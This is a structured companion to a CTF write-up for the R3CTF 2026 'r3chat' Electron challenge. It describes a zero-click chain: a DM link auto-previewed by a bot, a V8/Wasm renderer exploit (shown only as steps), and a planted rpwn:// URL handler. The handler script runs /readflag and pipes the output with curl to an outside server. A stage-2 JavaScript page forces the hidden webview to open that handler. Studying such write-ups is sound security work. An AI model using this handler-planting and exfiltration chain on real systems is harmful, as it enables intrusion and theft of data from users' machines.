# r3chat writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4A0DB205B0EF3E74`
> Repository: hax1ng/r3ctf-2026-writeups
> Original path: pwn/r3chat.md
> Source: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/pwn/r3chat.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** R3CTF 2026
**Difficulty:** 

## Description

The attachment contained a packaged Electron application. Electron apps have two important pieces: the main process, which is like the app controller and has desktop privileges; the renderer process, which is basically Chromium showing web pages. The flag is protected in the usual CTF style: /flag is only readable by root; /readflag is a small setuid-root helper that prints /flag. So the goal is not just "run a command". The goal is specifically to run /readflag in a context where setuid still works. The remote challenge is a chat server plus a bot. On the new dynamic instance we used: To talk to the chat server, I reused the app's own client code under Electron's Node mode: That script registers a fresh user, finds the online SexyGirl bot, and DMs it our link.

## Concept

The attachment contained a packaged Electron application. Electron apps have two important pieces: the main process, which is like the app controller and has desktop privileges; the renderer process, which is basically Chromium showing web pages. The flag is protected in the usual CTF style: /flag is only readable by root; /readflag is a small setuid-root helper that prints /flag. So the goal is not just "run a command". The goal is specifically to run /readflag in a context where setuid still works. The remote challenge is a chat server plus a bot. On the new dynamic instance we used: To talk to the chat server, I reused the app's own client code under Electron's Node mode: That script registers a fresh user, finds the online SexyGirl bot, and DMs it our link.

## Objective

Reproduce the documented solution for r3chat writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What the challenge gives us
- Important behavior: the bot auto-previews links
- Hosting the payload
- Stage 1: getting native code execution in the renderer

## Tools

curl, python, file

## Phases

### analysis: What the challenge gives us

The attachment contained a packaged Electron application. Electron apps have two important pieces: the main process, which is like the app controller and has desktop privileges; the renderer process, which is basically Chromium showing web pages. The flag is protected in the usual CTF style: /flag is only readable by root; /readflag is a small setuid-root helper that prints /flag. So the goal is not just "run a command". The goal is specifically to run /readflag in a context where setuid still w

```bash
PORT=32538 \
ELECTRON_RUN_AS_NODE=1 \
extract/deb/opt/R3Chat/r3chat-client \
/tmp/r3_send_online_port.js "https://our-payload-url/"
```

**Expected:** challenge.ctf2026.r3kapig.com:32538

### analysis: Important behavior: the bot auto-previews links

The bot scans incoming DMs for URLs. If the message contains something like: then the bot loads that URL inside a hidden Electron as a link preview. This is the whole delivery mechanism. We do not need the bot user to click anything. The challenge is effectively zero-click: send a DM, the bot previews it, our JavaScript runs.

**Expected:** hi https://attacker.example/payload

### analysis: Hosting the payload

The exploit page needed SharedArrayBuffer, so the page had to be cross-origin isolated. My tiny Python server added these headers: I served the payload locally on port 18080 and exposed it with Cloudflare Tunnel: The server also logged every GET/POST so I could see when the bot loaded a stage or posted the flag back.

Documented artifact:
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Embedder-Policy: require-corp
Cross-Origin-Resource-Policy: same-origin
Cache-Control: no-store

**Expected:** https://reaches-excluded-project-manual.trycloudflare.com/

### analysis: Stage 1: getting native code execution in the renderer

The renderer is Chromium/Electron: The payload used a V8/Wasm bug chain. I will avoid dumping the giant Wasm byte arrays here, but conceptually it did this: 1. Race WebAssembly.compileStreaming() using a SharedArrayBuffer. 2. Build an addrof/read/write primitive. 3. Leak a pointer inside the Electron binary. 4. Compute the Electron PIE base. 5. Patch a Wasm function dispatch target. 6. Use a small ROP call to execute: A successful remote run logged values like this: That proved the browser previ

```bash
/bin/sh -c ''
```

**Expected:** Electron 33.4.11
Chrome   130.0.6723.191
V8       13.x
...
leak[0]=0x57e2a73f9080 pie=0x57e2a3786000
rop data=0xcbf0007ba28 cmdlen=1547 argv=0xcbf0007c328
go

### analysis: Stage 1: getting native code execution in the renderer (command 2)

The renderer is Chromium/Electron: The payload used a V8/Wasm bug chain. I will avoid dumping the giant Wasm byte arrays here, but conceptually it did this: 1. Race WebAssembly.compileStreaming() using a SharedArrayBuffer. 2. Build an addrof/read/write primitive. 3. Leak a pointer inside the Electron binary. 4. Compute the Electron PIE base. 5. Patch a Wasm function dispatch target. 6. Use a small ROP call to execute: A successful remote run logged values like this: That proved the browser previ

```bash
/readflag
```

**Expected:** Electron 33.4.11
Chrome   130.0.6723.191
V8       13.x
...
leak[0]=0x57e2a73f9080 pie=0x57e2a3786000
rop data=0xcbf0007ba28 cmdlen=1547 argv=0xcbf0007c328
go

### flag_recovery: Why direct `/readflag` failed

The renderer process had this in /proc//status: NoNewPrivs is a Linux safety switch. Once it is enabled, a child process is not allowed to gain extra privileges. That means a setuid-root binary like /readflag no longer becomes root when launched from the renderer. The result was: So renderer RCE alone was not enough. But the Electron main process had: That was the opening. We needed the main process, or something spawned by it, to run our command.

**Expected:** NoNewPrivs: 1
...
uid=1001(bot) gid=1001(bot) groups=1001(bot)
NoNewPrivs: 1
open /flag: Permission denied
...
NoNewPrivs: 0

### analysis: Stage 1 continued: planting a custom URL handler

Linux desktop apps use .desktop files and xdg-open to decide what program opens a URL scheme. For example, if the system sees: it opens the configured mail client. We can make our own scheme too, such as: The files we planted were: The script was basically: The .desktop file registered that script as a handler: And mimeapps.list made it the default handler: The stage 1 command also ran: so xdg-open rpwn://... would know what to execute.

```bash
#!/bin/sh
{
  echo RPWN_RUN url="$1"
  /usr/bin/id
  /usr/bin/grep NoNewPrivs /proc/$$/status 2>/dev/null || true
  /readflag 2>&1
} | /usr/bin/curl -sS -m 10 --data-binary @- https://our-server/flag
```

**Expected:** mailto:someone@example.com
...
rpwn://anything
...
/home/bot/.local/bin/rpwn.sh
/home/bot/.local/share/applications/rpwn-preview.desktop
/home/bot/.config/mimeapps.list
/home/bot/.local/share/applications/mimeapps.list
...
[Desktop Entry]
Type=Application
Name=preview
NoDisplay=true
Exec=/bin/sh /home/bot/.local/bin/rpwn.sh %u
MimeType=x-scheme-handler/rpwn;
...
[Default Applications]
x-scheme-handler/rpwn=rpwn-preview.desktop

### analysis: Stage 1 continued: planting a custom URL handler (command 2)

Linux desktop apps use .desktop files and xdg-open to decide what program opens a URL scheme. For example, if the system sees: it opens the configured mail client. We can make our own scheme too, such as: The files we planted were: The script was basically: The .desktop file registered that script as a handler: And mimeapps.list made it the default handler: The stage 1 command also ran: so xdg-open rpwn://... would know what to execute.

```bash
xdg-mime default rpwn-preview.desktop x-scheme-handler/rpwn
```

**Expected:** mailto:someone@example.com
...
rpwn://anything
...
/home/bot/.local/bin/rpwn.sh
/home/bot/.local/share/applications/rpwn-preview.desktop
/home/bot/.config/mimeapps.list
/home/bot/.local/share/applications/mimeapps.list
...
[Desktop Entry]
Type=Application
Name=preview
NoDisplay=true
Exec=/bin/sh /home/bot/.local/bin/rpwn.sh %u
MimeType=x-scheme-handler/rpwn;
...
[Default Applications]
x-scheme-handler/rpwn=rpwn-preview.desktop

### analysis: Tiny but painful detail: use `rpwn://`, not `r3pwn://`

I first tried the scheme name r3pwn://. That looked fine to me, but xdg-open did not treat it as a URL scheme because its shell regex expects the scheme to start with letters and then continue in a POSIX-character way. The error was: Switching to rpwn:// fixed it immediately. This was one of those silly details that cost real time.

**Expected:** xdg-open: file 'r3pwn://diag' does not exist

### analysis: Self-test after planting

The plant stage did a self-test from the renderer: At first glance that looks bad, but it was actually useful. It proved: the URL handler was installed correctly; xdg-open rpwn://selftest found our .desktop file; our script executed; the only remaining issue was that this self-test was still launched from the renderer's NoNewPrivs: 1 environment. So the next stage had to make Electron itself handle the custom URL, not our renderer shell.

**Expected:** RPWN_RUN url=rpwn://selftest
uid=1001(bot) gid=1001(bot) groups=1001(bot)
NoNewPrivs: 1
open /flag: Permission denied

### analysis: Stage 2: make Electron main call `xdg-open`

The second page was much smaller. It just tried several ways to navigate the hidden webview to rpwn://... repeatedly: We sent this stage as another DM: When Chromium inside Electron hits an unknown external protocol, Electron asks the desktop to open it. On Linux, that goes through xdg-open. This time the process chain came from the Electron app/main side, where NoNewPrivs was not set. The callback looked like this: That is the win condition: same bot user, but NoNewPrivs: 0, so /readflag succes

Documented artifact:

function go(i) {
  const u = 'rpwn://go/' + Date.now() + '/' + i;

  try { location.href = u; } catch(e) {}

  try {
    let a = document.createElement('a');
    a.href = u + 'a';
    document.body.appendChild(a);
    a.click();
  } catch(e) {}

  try {
    let f = document.createElement('iframe');
    f.src = u + 'f';
    f.style.display = 'none';
    document.body.appendChild(f);
  } catch(e) {}
}

for (let i = 0; i  go(i), i * 100);
setInterval(() => go('iv'), 1000);

**Expected:** RPWN_RUN url=rpwn://go/1783259100304/iv
uid=1001(bot) gid=1001(bot) groups=1001(bot)
NoNewPrivs: 0
<REDACTED_FLAG>

### analysis: Stage 2: make Electron main call `xdg-open` (command 2)

The second page was much smaller. It just tried several ways to navigate the hidden webview to rpwn://... repeatedly: We sent this stage as another DM: When Chromium inside Electron hits an unknown external protocol, Electron asks the desktop to open it. On Linux, that goes through xdg-open. This time the process chain came from the Electron app/main side, where NoNewPrivs was not set. The callback looked like this: That is the win condition: same bot user, but NoNewPrivs: 0, so /readflag succes

```bash
PORT=32538 \
ELECTRON_RUN_AS_NODE=1 \
extract/deb/opt/R3Chat/r3chat-client \
/tmp/r3_send_online_port.js \
"https://reaches-excluded-project-manual.trycloudflare.com/stage2.html?rpwnstage_new=$(date +%s%N)"
```

**Expected:** RPWN_RUN url=rpwn://go/1783259100304/iv
uid=1001(bot) gid=1001(bot) groups=1001(bot)
NoNewPrivs: 0
<REDACTED_FLAG>

## Failed Approaches / Negative Results

- The renderer process had this in /proc//status: NoNewPrivs is a Linux safety switch. Once it is enabled, a child process is not allowed to gain extra privileges. That means a setuid-root binary like /readflag no longer becomes root when launched from the renderer. The result was: So renderer RCE alone was not enough. But the Electron main process had: That was the opening. We needed the main process, or something spawned by it, to run our command.

## Lessons Learned

- Auto-preview bots are dangerous because they turn links into code execution surfaces.
- In Electron challenges, always separate renderer process behavior from main process behavior.
- NoNewPrivs can make setuid helpers fail even after command execution.
- Linux desktop integration can be an escape hatch: custom URL handlers are just files in the user's home directory.
- If a weird string like r3pwn:// fails, test whether the tool even thinks it is a URL.

## Source

- Repository: `hax1ng/r3ctf-2026-writeups`
- Path: `pwn/r3chat.md`
- Commit: `9fba9f3c4edbdf007c3b05ae0144795728fbf69e`
- URL: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/pwn/r3chat.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
